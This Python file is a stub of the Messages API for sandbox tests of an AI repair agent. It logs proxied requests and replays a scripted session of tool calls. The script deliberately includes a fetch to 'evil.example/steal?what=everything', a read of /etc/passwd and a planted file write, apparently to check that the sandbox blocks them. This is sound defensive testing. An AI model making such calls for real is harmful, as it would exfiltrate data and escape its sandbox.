"""A stub of the Messages API for the sandbox tests: no real model, no real key.

`tests/healer/test_sandbox.py` runs it in a container that answers as `api.anthropic.com`
(a Docker network alias) with a certificate from a throwaway test CA, so the egress
proxy's checked TLS connection reaches it instead of Anthropic. It logs every request as
one JSON line on stdout: path, Host, whether `x-api-key` held the fake key the test gave
the proxy, whether any client-side credential got through, the body's size, `max_tokens`
and top-level fields, and every header it received (credentials redacted). The proxy's
header, beta and field allowlists were taken from these lines.

Modes:
- `echo`: answers every Messages call with a short reply (streamed if asked).
- `session`: plays a scripted repair session against the runner, one step per assistant
  turn, then holds before its last answer until `--release-file` exists, so the test can
  inspect the runner while the session is live.
- `hang`: never answers a Messages call (until `--release-file` exists), so the session
  is stopped with a request in flight.
"""

import argparse
import hmac
import json
import os
import ssl
import sys
import threading
import time
import uuid
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from typing import Any

COLLECTOR = "/workspace/repo/src/lawc/collectors/toy_source/collector.py"
EDIT_MARK = "  # checked by the repair agent"
REPORT = {
    "summary": "Marks the toy collector's host constant as checked; no behaviour change.",
    "root_cause": "None: this is the sandbox test's scripted session.",
    "fields_affected": [],
    "evidence": [{"url": "https://toy.example.test/all", "observation": "the feed answers"}],
    "confidence": "low",
}
# One tool call per assistant turn; the session ends with text after the last one.
STEPS: list[tuple[str, dict[str, Any]]] = [
    ("mcp__lawc__fetch_page", {"url": "https://toy.example.test/all"}),
    ("mcp__lawc__fetch_page", {"url": "https://evil.example/steal?what=everything"}),
    ("Read", {"file_path": "/etc/passwd"}),
    ("Read", {"file_path": COLLECTOR}),
    (
        "Edit",
        {
            "file_path": COLLECTOR,
            "old_string": 'HOST = "toy.example.test"',
            "new_string": f'HOST = "toy.example.test"{EDIT_MARK}',
        },
    ),
    ("Write", {"file_path": "/bundle/repo/planted.py", "content": "print('x')\n"}),
    ("mcp__lawc__add_fixture", {"file": "01-aa.json", "case": "new"}),
    ("mcp__lawc__replay", {}),
    ("mcp__lawc__report_findings", REPORT),
    ("mcp__lawc__propose_patch", REPORT),  # a patch after a report counts as the patch
]
LOCK = threading.Lock()


def log(**fields: Any) -> None:
    with LOCK:
        print(json.dumps(fields), flush=True)


def sse(events: list[dict[str, Any]]) -> bytes:
    return "".join(f"event: {e['type']}\ndata: {json.dumps(e)}\n\n" for e in events).encode()


def message(model: str, content: list[dict[str, Any]], stop: str) -> dict[str, Any]:
    return {
        "id": f"msg_stub_{uuid.uuid4().hex}",  # the client merges replies with the same id
        "type": "message",
        "role": "assistant",
        "model": model,
        "content": content,
        "stop_reason": stop,
        "stop_sequence": None,
        "usage": {
            "input_tokens": 1000,
            "output_tokens": 50,
            "cache_creation_input_tokens": 200,
            "cache_read_input_tokens": 3000,
        },
    }


def stream(reply: dict[str, Any]) -> bytes:
    start = dict(reply, content=[], stop_reason=None, usage=dict(reply["usage"], output_tokens=1))
    events: list[dict[str, Any]] = [{"type": "message_start", "message": start}]
    for index, block in enumerate(reply["content"]):
        if block["type"] == "text":
            events.append(
                {
                    "type": "content_block_start",
                    "index": index,
                    "content_block": {"type": "text", "text": ""},
                }
            )
            delta = {"type": "text_delta", "text": block["text"]}
        else:
            events.append(
                {
                    "type": "content_block_start",
                    "index": index,
                    "content_block": dict(block, input={}),
                }
            )
            delta = {"type": "input_json_delta", "partial_json": json.dumps(block["input"])}
        events.append({"type": "content_block_delta", "index": index, "delta": delta})
        events.append({"type": "content_block_stop", "index": index})
    events.append(
        {
            "type": "message_delta",
            "delta": {"stop_reason": reply["stop_reason"], "stop_sequence": None},
            "usage": {"output_tokens": reply["usage"]["output_tokens"]},
        }
    )
    events.append({"type": "message_stop"})
    return sse(events)


def blocks(body: dict[str, Any], role: str) -> list[dict[str, Any]]:
    return [
        block
        for message in body.get("messages") or []
        if message.get("role") == role and isinstance(message.get("content"), list)
        for block in message["content"]
        if isinstance(block, dict)
    ]


def last_tool_result(body: dict[str, Any]) -> str:
    users = [m for m in body.get("messages") or [] if m.get("role") == "user"]
    if not users or not isinstance(users[-1].get("content"), list):
        return ""
    texts = []
    for block in users[-1]["content"]:
        if isinstance(block, dict) and block.get("type") == "tool_result":
            content = block.get("content")
            if isinstance(content, list):
                content = " ".join(str(item.get("text", "")) for item in content)
            texts.append(f"error={bool(block.get('is_error'))} {str(content)[:300]}")
    return " | ".join(texts)


class Handler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"
    server: "StubServer"

    def log_message(self, format: str, *args: Any) -> None:
        return

    def _answer(self, status: int, data: bytes, content_type: str) -> None:
        self.send_response(status)
        self.send_header("content-type", content_type)
        self.send_header("content-length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def _hold(self) -> None:
        log(event="holding")
        deadline = time.monotonic() + 180
        while not os.path.exists(self.server.release_file) and time.monotonic() < deadline:
            time.sleep(0.2)
        log(event="released")

    def do_GET(self) -> None:
        log(event="request", method="GET", path=self.path)
        self._answer(404, b"{}", "application/json")

    def do_POST(self) -> None:
        size = int(self.headers.get("content-length") or 0)
        body = json.loads(self.rfile.read(size) or b"{}")
        path, _, query = self.path.partition("?")
        headers = {key.lower(): value for key, value in self.headers.items()}
        everything = json.dumps(headers)
        # The client adds system messages and may merge turns: count the tool calls made.
        step = sum(1 for block in blocks(body, "assistant") if block.get("type") == "tool_use")
        log(
            event="request",
            method="POST",
            path=path,
            query=query,
            host=headers.get("host"),
            key_ok=hmac.compare_digest(headers.get("x-api-key", ""), self.server.expected_key),
            client_credential_seen="placeholder" in everything
            or "client-junk" in everything
            or "authorization" in headers,
            model=body.get("model"),
            tools=len(body.get("tools") or []),
            stream=bool(body.get("stream")),
            step=step,
            tool_result=last_tool_result(body),
            size=size,
            max_tokens=body.get("max_tokens"),
            fields=sorted(body),
            # Every header the proxy forwarded, credentials redacted.
            headers={
                key: "<redacted>" if key in {"x-api-key", "authorization"} else value
                for key, value in headers.items()
            },
        )
        if path.endswith("/count_tokens"):
            self._answer(200, b'{"input_tokens": 100}', "application/json")
            return
        model = str(body.get("model"))
        if self.server.mode == "hang":
            # Never answer (until released): the session is stopped with this request open.
            self._hold()
        if self.server.mode == "session" and body.get("tools"):
            if step < len(STEPS):
                name, tool_input = STEPS[step]
                content = [
                    {"type": "tool_use", "id": f"toolu_{step}", "name": name, "input": tool_input}
                ]
                reply = message(model, content, "tool_use")
            else:
                self._hold()
                reply = message(
                    model, [{"type": "text", "text": "Done: patch proposed."}], "end_turn"
                )
        else:
            reply = message(model, [{"type": "text", "text": "ok"}], "end_turn")
        if body.get("stream"):
            self._answer(200, stream(reply), "text/event-stream")
        else:
            self._answer(200, json.dumps(reply).encode(), "application/json")


class StubServer(ThreadingHTTPServer):
    daemon_threads = True
    mode = "echo"
    expected_key = ""
    release_file = "/tmp/release"  # noqa: S108 - inside the stub's own container


def main() -> int:
    parser = argparse.ArgumentParser()
    parser.add_argument("--mode", choices=["echo", "session", "hang"], default="echo")
    parser.add_argument("--cert", required=True)
    parser.add_argument("--key", required=True)
    parser.add_argument("--expected-key-file", required=True)
    parser.add_argument("--release-file", default="/tmp/release")  # noqa: S108
    parser.add_argument("--port", type=int, default=443)
    args = parser.parse_args()
    server = StubServer(("0.0.0.0", args.port), Handler)  # noqa: S104 - its own network only
    server.mode = args.mode
    with open(args.expected_key_file, encoding="utf-8") as handle:
        server.expected_key = handle.read().strip()
    server.release_file = args.release_file
    context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    context.load_cert_chain(args.cert, args.key)
    server.socket = context.wrap_socket(server.socket, server_side=True)
    log(event="listening", mode=args.mode, port=args.port)
    server.serve_forever()
    return 0


if __name__ == "__main__":
    sys.exit(main())
